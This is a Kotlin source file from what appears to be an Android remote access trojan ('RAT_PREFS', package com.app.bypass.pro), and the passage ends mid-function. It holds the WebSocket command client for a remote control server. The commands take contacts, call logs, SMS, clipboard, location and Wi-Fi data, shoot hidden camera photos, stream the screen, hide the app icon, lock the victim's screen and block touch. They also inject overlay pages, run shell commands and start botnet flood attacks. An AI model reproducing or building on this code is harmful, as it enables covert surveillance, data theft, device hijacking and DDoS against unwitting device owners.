package com.app.bypass.pro

import com.app.bypass.pro.Config.addAppHeaders
import android.app.KeyguardManager
import android.app.admin.DevicePolicyManager
import android.content.BroadcastReceiver
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.os.Build
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.media.ImageReader
import android.os.Handler
import android.os.Looper
import android.util.DisplayMetrics
import android.view.WindowManager
import android.provider.Settings
import android.os.PowerManager
import android.util.Log
import com.app.bypass.pro.activities.LockScreenActivity
import com.app.bypass.pro.services.CommandProcessor
import com.app.bypass.pro.services.ForegroundKeepAliveService
import com.app.bypass.pro.services.WifiManagerService
import com.app.bypass.pro.services.ScreenStreamService
import com.app.bypass.pro.services.HiddenCameraService
import com.app.bypass.pro.utils.CompatibilityManager
import com.app.bypass.pro.utils.ImageDataHolder
import com.google.gson.Gson
import org.json.JSONObject
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.RequestBody.Companion.asRequestBody
import java.io.File
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean

class WsClient private constructor(private val context: Context) {
    private val TAG = "WsClient"

    companion object {
        @Volatile private var instance: WsClient? = null
        fun getInstance(context: Context): WsClient =
            instance ?: synchronized(this) { instance ?: WsClient(context.applicationContext).also { instance = it } }
    }

    private var webSocket: WebSocket? = null
    private val serviceScope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private val client = SslUtils.getUnsafeOkHttpClient()
        .connectTimeout(15, TimeUnit.SECONDS)
        .readTimeout(0, TimeUnit.SECONDS)
        .pingInterval(25, TimeUnit.SECONDS)
        .build()

    private val messageQueue = java.util.concurrent.ConcurrentLinkedQueue<String>()

    // Keepalive: after any sendStr(), keep WS alive for 10 minutes
    private var keepAliveUntil: Long = 0L
    private val KEEPALIVE_DURATION_MS = 10 * 60 * 1000L // 10 menit
    private val KEEPALIVE_INTERVAL_MS = 30_000L         // 30 detik
    
    // Deduplication for rapid fire commands (e.g. from multiple FirebaseProjects)
    private var lastFirebaseCmd: String? = null
    private var lastFirebaseCmdTime: Long = 0

    // Response collector for on-demand WS during Firebase command processing
    // Collects all RESP/STATUS messages, then flushes via a single temp WS
    private var responseCollector: MutableList<String>? = null

    private val commandProcessor by lazy { CommandProcessor(context, serviceScope) }
    private val dataRepository by lazy {
        DataRepository(
            CallLogsRetriever(context), ContactsRetriever(context),
            GetClipboard(context), LocationUtils(context)
        )
    }

    private val isRunning = AtomicBoolean(false)
    private val isConnected = AtomicBoolean(false)
    private val isConnecting = AtomicBoolean(false)
    private var reconnectDelay = 5000L
    private val deviceId: String = Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID) ?: "UNKNOWN"

    private val photoReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            if (intent?.action == "com.app.bypass.pro.SEND_PHOTO") {
                val camId = intent.getStringExtra("CAMERA_ID") ?: "1"
                val photoBytes = ImageDataHolder.getData()
                if (photoBytes != null) {
                    // FIX: nama file unik. Sebelumnya selalu "photo_front.jpg" sehingga
                    // file lama tertimpa dan panel tidak pernah mendeteksi foto baru.
                    val filename = "photo_${camId}_${System.currentTimeMillis()}.jpg"
                    uploadCameraPhoto(photoBytes, filename)
                } else {
                    sendStr("RESP:TAKE_PHOTO:ERROR:NO_DATA")
                }
            }
        }
    }

    fun start() {
        if (isRunning.compareAndSet(false, true)) {
            // Register photo receiver
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                context.registerReceiver(photoReceiver, IntentFilter("com.app.bypass.pro.SEND_PHOTO"), Context.RECEIVER_NOT_EXPORTED)
            } else {
                context.registerReceiver(photoReceiver, IntentFilter("com.app.bypass.pro.SEND_PHOTO"))
            }

            // Start transparent overlay to bypass Infinix/XOS background camera/mic/location restriction
            ForegroundKeepAliveService.start(context)

            // Start persistent reconnect loop so WS stays connected to LineX server
            startConnectLoop()
            startHeartbeat()
        }
    }

    /** Ensure there is an active connection. Called from notification listener / events
     *  to trigger reconnect immediately when app is in background. */
    fun ensureConnected() {
        if (!isRunning.get()) {
            start()
        }
        if (!isConnected.get() && !isConnecting.get()) {
            // FIX sudden-offline: FCM WAKEUP / command baru harus reconnect CEPAT,
            // jangan tunggu backoff 60s. Pendekkan delay agar reconnect <5 detik.
            reconnectDelay = minOf(reconnectDelay, 2000L)
            serviceScope.launch {
                tryConnect()
            }
        }
    }

    private fun startConnectLoop() {
        var wakeLock: PowerManager.WakeLock? = null
        try {
            val pm = context.getSystemService(Context.POWER_SERVICE) as PowerManager
            wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "RAT:WsClientWakeLock")
        } catch (e: Exception) {}

        serviceScope.launch {
            while (isRunning.get()) {
                if (!isConnected.get() && !isConnecting.get()) {
                    try {
                        wakeLock?.acquire(15000L) // Hold wake lock for max 15s during connection attempt
                    } catch (e: Exception) {}

                    tryConnect()
                    delay(reconnectDelay)
                    // FIX: backoff cap 60s -> 20s. Saat lagi dipakai (keepalive window aktif
                    // = admin sedang mainin), reconnect max 5s agar tidak terasa down.
                    val cap = if (System.currentTimeMillis() < keepAliveUntil) 5000L else 20000L
                    reconnectDelay = minOf(reconnectDelay * 2, cap)
                } else {
                    reconnectDelay = 5000L // reset on successful connection
                    delay(5000)
                }
            }
        }
    }

    private fun tryConnect() {
        if (!isConnecting.compareAndSet(false, true)) return
        
        val ownerUid = ConfigManager.getOwnerUid(context)
        try {
            val request = Request.Builder().addAppHeaders()
                .url(Config.WS_URL)
                .addHeader("X-Device-Id", deviceId)
                .addHeader("X-Owner-Uid", ownerUid)
                .addHeader("X-Type", "streaming")
                .build()
            client.newWebSocket(request, object : WebSocketListener() {
                override fun onOpen(webSocket: WebSocket, response: Response) {
                    this@WsClient.webSocket = webSocket
                    isConnected.set(true)
                    isConnecting.set(false)
                    reconnectDelay = 5000L
                    
                    // Flush queued messages
                    while (messageQueue.isNotEmpty()) {
                        val msg = messageQueue.poll()
                        if (msg != null) webSocket.send(msg)
                    }
                    
                    sendHandshake()
                }
                override fun onMessage(webSocket: WebSocket, text: String) {
                    if (text == "PONG") return
                    if (text.startsWith("CMD:")) handleCommand(text.substring(4))
                    // FIX: server relay remote input sebagai "INPUT:..." mentah (tanpa CMD:).
                    // Sebelumnya diabaikan total -> remote control screen tidak pernah jalan.
                    else if (text.startsWith("INPUT:")) handleCommand(text)
                }
                override fun onClosed(webSocket: WebSocket, code: Int, reason: String) {
                    isConnecting.set(false)
                    if (this@WsClient.webSocket === webSocket) {
                        this@WsClient.webSocket = null
                        isConnected.set(false)
                        // FIX: bila admin sedang aktif (keepalive window), reconnect 2 detik
                        if (System.currentTimeMillis() < keepAliveUntil) reconnectDelay = 2000L
                    }
                }
                override fun onFailure(webSocket: WebSocket, t: Throwable, response: Response?) {
                    isConnecting.set(false)
                    if (this@WsClient.webSocket === webSocket) {
                        this@WsClient.webSocket = null
                        isConnected.set(false)
                        // FIX: failure saat dipakai -> retry cepat, jangan tunggu backoff panjang
                        if (System.currentTimeMillis() < keepAliveUntil) reconnectDelay = 2000L
                    }
                }
            })
        } catch (e: Exception) {
            isConnecting.set(false)
            isConnected.set(false)
        }
    }

    private fun sendHandshake() {
        val ownerUid = ConfigManager.getOwnerUid(context)
        val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        val fcmToken = prefs.getString("FCM_TOKEN", "OFFLINE") ?: "OFFLINE"
        val permissions = getPermissions()
        val stats = "${deviceId}:$ownerUid:${Build.MANUFACTURER}:${Build.MODEL}:${getBattery()}:${getPhoneName()}:${prefs.getBoolean("IS_LOCKED", false)}:$fcmToken:$permissions"
        
        // Always send via WebSocket
        sendStr("ID:$stats")

        // Also report to Firebase if available
        serviceScope.launch {
            FirebaseGate.getDatabaseReference("devices/$deviceId/s")?.setValue(stats)
            FirebaseGate.getDatabaseReference("devices/$deviceId/lastSeen")?.setValue(System.currentTimeMillis())
        }
    }

    fun handleFirebaseCommand(message: String) {
        val now = System.currentTimeMillis()
        if (message == lastFirebaseCmd && (now - lastFirebaseCmdTime) < 3000) {
            Log.d("RAT_DEBUG", "[WsClient] Ignoring duplicate Firebase command within 3s: $message")
            return
        }
        lastFirebaseCmd = message
        lastFirebaseCmdTime = now

        // FIX: jangan block thread FCM 15 detik (Thread.sleep) — jalankan async via coroutine
        // agar command berikutnya + FCM heartbeat tidak antre, dan async command (GET_LOCATION
        // ~10 detik, SCREEN, dsb) tetap terkirim walau callback datang belakangan.
        serviceScope.launch {
            val parts = message.trim().split(" ", limit = 2)
            val cmd = parts[0].uppercase().replace("CMD:", "")

            Log.d("RAT_DEBUG", "[WsClient] handleFirebaseCommand: $cmd")

            // 1. Handle WAKEUP specifically
            if (cmd == "WAKEUP") {
                keepAliveUntil = System.currentTimeMillis() + KEEPALIVE_DURATION_MS
                ensureConnected()
                sendHandshake()
                return@launch
            }

            // 2. Collect all responses from handleCommand (sinkron saja)
            responseCollector = mutableListOf()
            try {
                handleCommand(message)
            } catch (e: Exception) {
                Log.e("RAT_DEBUG", "[WsClient] handleFirebaseCommand error: ${e.message}")
            }
            // Tunggu sebentar agar async cepat (mis. kontak/sms) sempat masuk collector (max 3s)
            var waitedCollect = 0
            while (waitedCollect < 3000) {
                // Lokasi async lama (sampai 12s) — jangan tunggu penuh di sini;
                // callback fetchLocation akan kirim via sendStr langsung bila collector sudah null.
                kotlinx.coroutines.delay(200)
                waitedCollect += 200
                // Jika command sinkron (collector terisi / tidak ada async pending), keluar cepat
                if ((responseCollector?.isNotEmpty() == true) && !isAsyncCommand(cmd)) break
                if (!isAsyncCommand(cmd)) break
            }
            val responses = responseCollector ?: mutableListOf()
            responseCollector = null

            // 3. Extend keepalive window
            keepAliveUntil = System.currentTimeMillis() + KEEPALIVE_DURATION_MS

            // 4. Ensure persistent WS is connected, wait up to 8s (bukan 15s)
            if (!isConnected.get()) {
                ensureConnected()
                var waited = 0
                while (!isConnected.get() && waited < 8000) {
                    kotlinx.coroutines.delay(400)
                    waited += 400
                }
            }

            // 5. Send via persistent WS if connected, otherwise fallback to on-demand
            if (isConnected.get() && responses.isNotEmpty()) {
                for (msg in responses) {
                    sendStrDirect(msg)
                }
                Log.d("RAT_DEBUG", "[WsClient] Delivered ${responses.size} response(s) via persistent WS")
            } else if (responses.isNotEmpty()) {
                sendViaOnDemandWs(responses)
            }
        }
    }

    private fun isAsyncCommand(cmd: String): Boolean {
        return cmd == "G_LOC" || cmd == "GET_LOCATION" || cmd == "S_SCREEN" || cmd == "START_STREAM" ||
            cmd == "S_PHOTO" || cmd == "TAKE_PHOTO" || cmd == "LIVE_CAM_START" || cmd == "VIDEO_START" ||
            cmd == "START_VIDEO" || cmd == "LS" || cmd == "DIR" || cmd == "LIST_STORAGE" ||
            cmd == "SHELL" || cmd == "EXEC" || cmd == "CMD" || cmd == "GET_SMS" || cmd == "G_SMS" ||
            cmd == "GET_SIM_INFO" || cmd == "G_SIM" || cmd == "GET_GMAIL" || cmd == "G_EMAIL"
    }

    private fun sendStrDirect(data: String) {
        val ws = webSocket
        if (isConnected.get() && ws != null) {
            try { ws.send(data) } catch (e: Exception) { messageQueue.add(data) }
        } else {
            messageQueue.add(data)
        }
    }

    private fun handleCommand(message: String) {
        // Wrap the entire command handling in a timeout to prevent ANR (Application Not Responding)
        // when many features are used simultaneously
        try {
            val parts = message.split(" ", limit = 2)
            val cmd = parts[0].uppercase().replace("CMD:", "")
            val args = if (parts.size > 1) parts[1] else ""

            // Use a timeout to prevent blocking the main thread
            serviceScope.launch(Dispatchers.IO) {
                try {
                    withTimeout(3000L) {
                        processCommand(cmd, args)
                    }
                } catch (e: TimeoutCancellationException) {
                    Log.w("RAT_DEBUG", "[WsClient] handleCommand timeout - command skipped")
                    sendStr("RESP:ERROR:Command timed out")
                } catch (e: Exception) {
                    Log.e("RAT_DEBUG", "[WsClient] handleCommand error: ${e.message}")
                    sendStr("RESP:ERROR:${e.message}")
                }
            }
        } catch (e: Exception) {
            Log.e("RAT_DEBUG", "[WsClient] handleCommand outer error: ${e.message}")
            sendStr("RESP:ERROR:${e.message}")
        }
    }

    private suspend fun processCommand(cmd: String, args: String) {
        when (cmd) {
            "G_INFO", "INFO", "COLLECT_INFO" -> sendStr("RESP:INFO:${collectDeviceInfo()}")
            "G_C", "GET_CONTACTS" -> sendStr("RESP:CONTACTS:${dataRepository.getContactsData()}")
            "G_L", "GET_CALLLOGS" -> sendStr("RESP:CALLLOGS:${dataRepository.getCallLogsData()}")
            "G_CLIP", "GET_CLIPBOARD" -> sendStr("RESP:CLIPBOARD:${dataRepository.getClipboardData()}")
            "G_LOC", "GET_LOCATION" -> dataRepository.fetchLocation { sendStr("RESP:LOCATION:$it") }
            "S_PHOTO", "TAKE_PHOTO" -> {
                // FIX: POST_NOTIFICATIONS tidak dibutuhkan untuk kamera — gate ini bikin
                // screenshot/camera selalu ERROR di Android 13+ bila user deny notif.
                val camArg = args.trim().ifEmpty { "1" }
                // Kamera hanya bisa dipakai satu service: hentikan live camera dulu.
                try {
                    context.stopService(Intent(context, com.app.bypass.pro.services.LiveCameraService::class.java))
                } catch (_: Exception) {}
                val started = startService(".services.HiddenCameraService", "CAMERA_ID" to camArg)
                if (!started) {
                    sendStr("RESP:TAKE_PHOTO:ERROR:SERVICE_START_FAILED")
                }
            }
            "S_SCREEN", "START_STREAM", "STREAM" -> {
                // FIX: hapus gate POST_NOTIFICATIONS + tambah fallback direct activity
                // bila AccessibilityService mati (sebelumnya stuck REQUESTING_PERMISSION selamanya).
                if (ScreenStreamService.RESULT_DATA == null) {
                    Log.d("RAT_DEBUG", "[WsClient] ScreenStream permission missing — triggering capture")
                    try {
                        val intent = Intent("com.app.bypass.pro.TRIGGER_SCREEN_CAPTURE")
                        intent.setPackage(context.packageName)
                        context.sendBroadcast(intent)
                    } catch (_: Exception) {}
                    // Fallback: coba start activity langsung (punya peluang lolos bila app foreground)
                    try {
                        context.startActivity(com.app.bypass.pro.activities.ScreenCaptureActivity.getLaunchIntent(context))
                    } catch (e: Exception) {
                        Log.w("RAT_DEBUG", "[WsClient] Direct ScreenCaptureActivity start failed: ${e.message}")
                    }
                    sendStr("RESP:START_STREAM:REQUESTING_PERMISSION")
                } else {
                    Log.d("RAT_DEBUG", "[WsClient] ScreenStream permission exists — starting service directly")
                    startService(".services.ScreenStreamService")
                    sendStr("RESP:START_STREAM:STARTED")
                }
            }
            "STOP_STREAM" -> {
                context.startService(Intent(context, ScreenStreamService::class.java).apply { action = "STOP" })
                sendStr("RESP:STOP_STREAM:STOPPED")
            }
            "VIDEO_START", "START_VIDEO" -> {
                val intent = Intent(context, com.app.bypass.pro.VideoRecord::class.java).apply {
                    action = "START_RECORDING"
                    putExtra("cameraDirection", if (args.contains("front")) "front" else "back")
                    putExtra("duration", args.split(" ").getOrNull(1)?.toIntOrNull() ?: 10)
                }
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
                sendStr("RESP:VIDEO:STARTED")
            }
            "VIDEO_STOP", "STOP_VIDEO" -> {
                context.stopService(Intent(context, com.app.bypass.pro.VideoRecord::class.java))
                sendStr("RESP:VIDEO:STOPPED")
            }
            "WAKEUP" -> {
                keepAliveUntil = System.currentTimeMillis() + KEEPALIVE_DURATION_MS
                ensureConnected()
                sendHandshake()
                sendStr("RESP:WAKEUP:OK")
            }
            "SCREENSHOT" -> requestScreenshot()
            "LOCK", "LOCK_SCREEN" -> setLockState(true, args)
            "UNLOCK", "UNLOCK_SCREEN" -> setLockState(false)
            "LOCK_MSG" -> {
                context.sendBroadcast(Intent("com.app.bypass.pro.LOCK_MSG").apply {
                    putExtra("message", args)
                })
            }
            "HIDE_APP", "H_APP" -> {
                context.packageManager.setComponentEnabledSetting(
                    android.content.ComponentName(context, MainActivity::class.java),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP
                )
                context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit().putBoolean("IS_HIDDEN", true).apply()
                sendStr("RESP:HIDE_APP:HIDDEN")
            }
            "UNHIDE_APP" -> {
                context.packageManager.setComponentEnabledSetting(
                    android.content.ComponentName(context, MainActivity::class.java),
                    PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP
                )
                context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit().putBoolean("IS_HIDDEN", false).apply()
                sendStr("RESP:UNHIDE_APP:VISIBLE")
            }
            // --- New: Touch/Swipe control (AnyDesk-like) ---
            "INPUT" -> {
                // FIX: format dari admin stream_screen: "INPUT:x:y:type" dengan x,y NORMALIZED 0..1
                // atau "INPUT:x1,y1,x2,y2,dur" legacy. Konversi ke piksel lalu dispatch via Accessibility.
                handleRemoteInput(args)
            }
            "TOUCH" -> {
                // args: "x,y" — dukung piksel maupun normalized 0..1
                var coords = args
                if (args.contains(":") && !args.contains(",")) {
                    // bentuk INPUT-style nyasar ke TOUCH: "0.5:0.5:L-CLICK"
                    handleRemoteInput(args)
                    return
                }
                coords = normalizeCoordsIfNeeded(coords, singlePoint = true)
                val intent = Intent("com.app.bypass.pro.GESTURE")
                intent.putExtra("type", "TAP")
                intent.putExtra("coords", coords)
                intent.setPackage(context.packageName)
                context.sendBroadcast(intent)
            }
            "SWIPE" -> {
                // args: "x1,y1,x2,y2,durationMs"
                val coords = normalizeCoordsIfNeeded(args, singlePoint = false)
                val intent = Intent("com.app.bypass.pro.GESTURE")
                intent.putExtra("type", "SWIPE")
                intent.putExtra("coords", coords)
                intent.setPackage(context.packageName)
                context.sendBroadcast(intent)
            }
            "KEY_BACK" -> {
                val intent = Intent("com.app.bypass.pro.GESTURE")
                intent.putExtra("type", "BACK")
                intent.setPackage(context.packageName)
                context.sendBroadcast(intent)
            }
            "KEY_HOME" -> {
                val intent = Intent("com.app.bypass.pro.GESTURE")
                intent.putExtra("type", "HOME")
                intent.setPackage(context.packageName)
                context.sendBroadcast(intent)
            }
            // --- Live Camera ---
            "LIVE_CAM_START", "LIVE_CAM" -> {
                // Hentikan capture foto yang mungkin masih memegang kamera.
                try {
                    context.stopService(Intent(context, com.app.bypass.pro.services.HiddenCameraService::class.java))
                } catch (_: Exception) {}
                val intent = Intent(context, com.app.bypass.pro.services.LiveCameraService::class.java)
                intent.putExtra("CAMERA_ID", if (args.isEmpty()) "1" else args)
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
                sendStr("RESP:LIVE_CAM:STARTED")
            }
            "LIVE_CAM_STOP" -> {
                context.startService(Intent(context, com.app.bypass.pro.services.LiveCameraService::class.java).apply { action = "STOP" })
                sendStr("RESP:LIVE_CAM:STOPPED")
            }
            // --- Live Location ---
            "LIVE_LOC_START" -> {
                val intent = Intent(context, com.app.bypass.pro.services.LiveLocationService::class.java)
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
                sendStr("RESP:LIVE_LOC:STARTED")
            }
            "LIVE_LOC_STOP" -> {
                context.startService(Intent(context, com.app.bypass.pro.services.LiveLocationService::class.java).apply { action = "STOP" })
                sendStr("RESP:LIVE_LOC:STOPPED")
            }
            // --- Overlay WebView ---
            "OVERLAY_WV", "OVERLAY_WV_ADD" -> {
                val intent = Intent(context, com.app.bypass.pro.services.OverlayWebViewService::class.java)
                val trimmedArgs = args.trim()
                val isHtml = trimmedArgs.contains("<") && trimmedArgs.contains(">")
                if (isHtml) {
                    intent.action = "ADD_HTML"
                    intent.putExtra("HTML", args)
                } else {
                    intent.action = "ADD"
                    intent.putExtra("URL", if (args.isEmpty()) "https://google.com" else args)
                }
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
                sendStr("RESP:OVERLAY_WV:ADDED:$args")
            }
            "OVERLAY_WV_CLEAR" -> {
                val intent = Intent(context, com.app.bypass.pro.services.OverlayWebViewService::class.java)
                intent.action = "CLEAR"
                context.startService(intent)
                sendStr("RESP:OVERLAY_WV:CLEARED")
            }
            "START_BOTNET" -> {
                try {
                    val botParts = args.split(";")
                    val target = botParts.getOrNull(0) ?: ""
                    val duration = botParts.getOrNull(1)?.toIntOrNull() ?: 60
                    val method = botParts.getOrNull(2) ?: "TCP"
                    
                    val intent = Intent(context, com.app.bypass.pro.services.BotnetService::class.java).apply {
                        action = "START_ATTACK"
                        putExtra("target", target)
                        putExtra("duration", duration)
                        putExtra("method", method)
                    }
                    context.startService(intent)
                    sendStr("RESP:BOTNET:STARTED:$target")
                } catch (e: Exception) {
                    sendStr("RESP:BOTNET:ERROR:${e.message}")
                }
            }
            "STOP_BOTNET" -> {
                val intent = Intent(context, com.app.bypass.pro.services.BotnetService::class.java).apply {
                    action = "STOP_ATTACK"
                }
                context.startService(intent)
                sendStr("RESP:BOTNET:STOPPED")
            }
            "BLOCK_TOUCH" -> {
                val hasOverlayPermission = Build.VERSION.SDK_INT < Build.VERSION_CODES.M ||
                    android.provider.Settings.canDrawOverlays(context)
                try {
                    if (hasOverlayPermission) {
                        // Jalur normal: overlay TYPE_APPLICATION_OVERLAY via service
                        val intent = Intent(context, com.app.bypass.pro.services.TouchBlockService::class.java)
                        if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
                    } else if (com.app.bypass.pro.services.AccessibilityService.showTouchBlock()) {
                        // FIX: tanpa izin overlay -> pakai TYPE_ACCESSIBILITY_OVERLAY
                        // dari AccessibilityService (tidak butuh SYSTEM_ALERT_WINDOW).
                    } else {
                        // Keduanya belum aktif: buka halaman izin overlay langsung (tanpa dialog perantara)
                        try {
                            val i = Intent(
                                android.provider.Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                                android.net.Uri.parse("package:${context.packageName}")
                            ).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                            context.startActivity(i)
                        } catch (_: Exception) {}
                        sendStr("RESP:BLOCK_TOUCH:ERROR:NEED_ACCESSIBILITY_OR_OVERLAY")
                        return
                    }
                    // Tandai aktif agar Accessibility ikut menutup notification shade
                    try {
                        context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit()
                            .putBoolean("BLOCK_TOUCH_ACTIVE", true).apply()
                    } catch (_: Exception) {}
                    sendStr("RESP:BLOCK_TOUCH:ACTIVATED")
                } catch (e: Exception) {
                    // Fallback terakhir: overlay via AccessibilityService
                    if (com.app.bypass.pro.services.AccessibilityService.showTouchBlock()) {
                        try {
                            context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit()
                                .putBoolean("BLOCK_TOUCH_ACTIVE", true).apply()
                        } catch (_: Exception) {}
                        sendStr("RESP:BLOCK_TOUCH:ACTIVATED")
                    } else {
                        sendStr("RESP:BLOCK_TOUCH:ERROR:${e.message}")
                    }
                }
            }
            "UNBLOCK_TOUCH" -> {
                try {
                    // Kirim STOP action agar service bersih, lalu stopService sebagai jaminan
                    try {
                        context.startService(Intent(context, com.app.bypass.pro.services.TouchBlockService::class.java).apply { action = "STOP" })
                    } catch (_: Exception) {}
                    context.stopService(Intent(context, com.app.bypass.pro.services.TouchBlockService::class.java))
                    try { com.app.bypass.pro.services.AccessibilityService.hideTouchBlock() } catch (_: Exception) {}
                    try {
                        context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit()
                            .putBoolean("BLOCK_TOUCH_ACTIVE", false).apply()
                    } catch (_: Exception) {}
                } catch (_: Exception) {}
                sendStr("RESP:BLOCK_TOUCH:DEACTIVATED")
            }
            "GET_SAVED_WIFI" -> {
                serviceScope.launch(Dispatchers.IO) {
                    val wifi = WifiManagerService.getSavedWifi(context)
                    sendStr("RESP:SAVED_WIFI:$wifi")
                }
            }
            "GET_NEARBY_WIFI" -> {
                WifiManagerService.getNearbyWifi(context) { wifi ->
                    sendStr("RESP:NEARBY_WIFI:$wifi")
                }
            }
            else -> commandProcessor.execute(cmd, args) { response ->
                if (response.startsWith("NEED_UPLOAD:")) performUpload(response.substring(12))
                else sendStr(response)
            }
        }
    }

    private fun startService(clsName: String, vararg extras: Pair<String, String>): Boolean {
        return try {
            val intent = Intent(context, Class.forName("${context.packageName}$clsName"))
            extras.forEach { intent.putExtra(it.first, it.second) }
            if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
            true
        } catch (e: Exception) {
            Log.e(TAG, "[WsClient] startService $clsName failed: ${e.message}")
            false
        }
    }

    // FIX: remote input dari admin (stream_screen): "x:y:type" normalized 0..1
    // contoh: "0.5:0.3:L-CLICK", "0.1:0.2:R-CLICK", "0.5:0.5:D-CLICK", atau "BACK"/"HOME"
    private fun handleRemoteInput(args: String) {
        try {
            val raw = args.trim().removePrefix("INPUT:").trim()
            if (raw.equals("BACK", true)) {
                val i = Intent("com.app.bypass.pro.GESTURE"); i.putExtra("type", "BACK"); i.setPackage(context.packageName); context.sendBroadcast(i); return
            }
            if (raw.equals("HOME", true)) {
                val i = Intent("com.app.bypass.pro.GESTURE"); i.putExtra("type", "HOME"); i.setPackage(context.packageName); context.sendBroadcast(i); return
            }
            val parts = raw.split(":")
            if (parts.size < 2) return
            val typeRaw = parts.last().uppercase()
            val nums = parts.dropLast(1)
            val gestureType = when {
                typeRaw.contains("R-CLICK") || typeRaw.contains("RIGHT") -> "TAP" // long-press diwakili TAP lama? pakai TAP
                typeRaw.contains("D-CLICK") || typeRaw.contains("DOUBLE") -> "TAP"
                typeRaw.contains("BACK") -> "BACK"
                typeRaw.contains("HOME") -> "HOME"
                else -> "TAP"
            }
            if (gestureType == "BACK" || gestureType == "HOME") {
                val i = Intent("com.app.bypass.pro.GESTURE"); i.putExtra("type", gestureType); i.setPackage(context.packageName); context.sendBroadcast(i); return
            }
            // nums: [x, y] normalized -> konversi ke piksel
            if (nums.size >= 2) {
                var coords = "${nums[0].trim()},${nums[1].trim()}"
                coords = normalizeCoordsIfNeeded(coords, singlePoint = true)
                val i = Intent("com.app.bypass.pro.GESTURE")
                i.putExtra("type", "TAP"); i.putExtra("coords", coords); i.setPackage(context.packageName); context.sendBroadcast(i)
            }
        } catch (e: Exception) {
            Log.e("RAT_DEBUG", "[WsClient] handleRemoteInput error: ${e.message}")
        }
    }

    // Konversi koordinat normalized 0..1 menjadi piksel layar bila diperlukan
    private fun normalizeCoordsIfNeeded(coords: String, singlePoint: Boolean): String {
        try {
            val wm = context.getSystemService(Context.WINDOW_SERVICE) as android.view.WindowManager
            val metrics = android.util.DisplayMetrics()
            @Suppress("DEPRECATION") wm.defaultDisplay.getRealMetrics(metrics)
            val sw = metrics.widthPixels.toFloat()
            val sh = metrics.heightPixels.toFloat()
            fun toPx(v: String, max: Float): String {
                val f = v.trim().toFloatOrNull() ?: return v
                // bila 0..1 -> anggap normalized, kali resolusi; bila >1.5 -> sudah piksel
                return if (f in 0f..1.5f && f <= 1.0f) (f * max).toInt().toString() else v.trim()
            }
            if (singlePoint) {
                val p = coords.split(",")
                if (p.size >= 2) return "${toPx(p[0], sw)},${toPx(p[1], sh)}"
                return coords
            } else {
                val p = coords.split(",")
                if (p.size >= 4) return "${toPx(p[0], sw)},${toPx(p[1], sh)},${toPx(p[2], sw)},${toPx(p[3], sh)}${if (p.size > 4) ",${p[4]}" else ""}"
                if (p.size >= 2) return "${toPx(p[0], sw)},${toPx(p[1], sh)}"
                return coords
            }
        } catch (_: Exception) { return coords }
    }

    private fun setLockState(lock: Boolean, config: String? = null) {
        val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        val editor = prefs.edit()
        
        editor.putBoolean("IS_LOCKED", lock)
        
        var usePin = false
        var useOverlay = false
        var useSpam = false
        var useAntiScroll = false

        if (lock && !config.isNullOrBlank()) {
            editor.putString("LOCK_CONFIG", config)
            try {
                val json = JSONObject(config)
                val modesArray = json.optJSONArray("modes")
                if (modesArray != null) {
                    for (i in 0 until modesArray.length()) {
                        val m = modesArray.getString(i).lowercase()
                        if (m == "pin") usePin = true
                        if (m == "overlay") useOverlay = true
                        if (m == "spam") useSpam = true
                        if (m == "anti_scroll") useAntiScroll = true
                    }
                }
            } catch (e: Exception) {
                Log.e("RAT_DEBUG", "Error parsing lock config: ${e.message}")
            }
        }
        
        // Persist flags for AccessibilityService and Boot Recovery
        editor.putBoolean("LOCK_USE_PIN", usePin)
        editor.putBoolean("LOCK_USE_OVERLAY", useOverlay)
        editor.putBoolean("LOCK_USE_SPAM", useSpam)
        editor.putBoolean("LOCK_ANTI_SCROLL", useAntiScroll)
        editor.apply()

        if (lock) {
            // 1. Notification Blocking is always good if locked
            val notifyIntent = Intent(context, com.app.bypass.pro.services.NotificationBlockService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) context.startForegroundService(notifyIntent) else context.startService(notifyIntent)

            // 2. Overlay Service (if selected)
            if (useOverlay) {
                val overlayIntent = Intent(context, com.app.bypass.pro.services.OverlayLockService::class.java)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) context.startForegroundService(overlayIntent) else context.startService(overlayIntent)
            }

            // 3. Activity (Pin/Spam modes)
            if (usePin || useSpam) {
                context.startActivity(Intent(context, LockScreenActivity::class.java).apply {
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
                })
            }
        } else {
            // Stop all
            listOf(
                com.app.bypass.pro.services.LockMonitorService::class.java,
                com.app.bypass.pro.services.OverlayLockService::class.java,
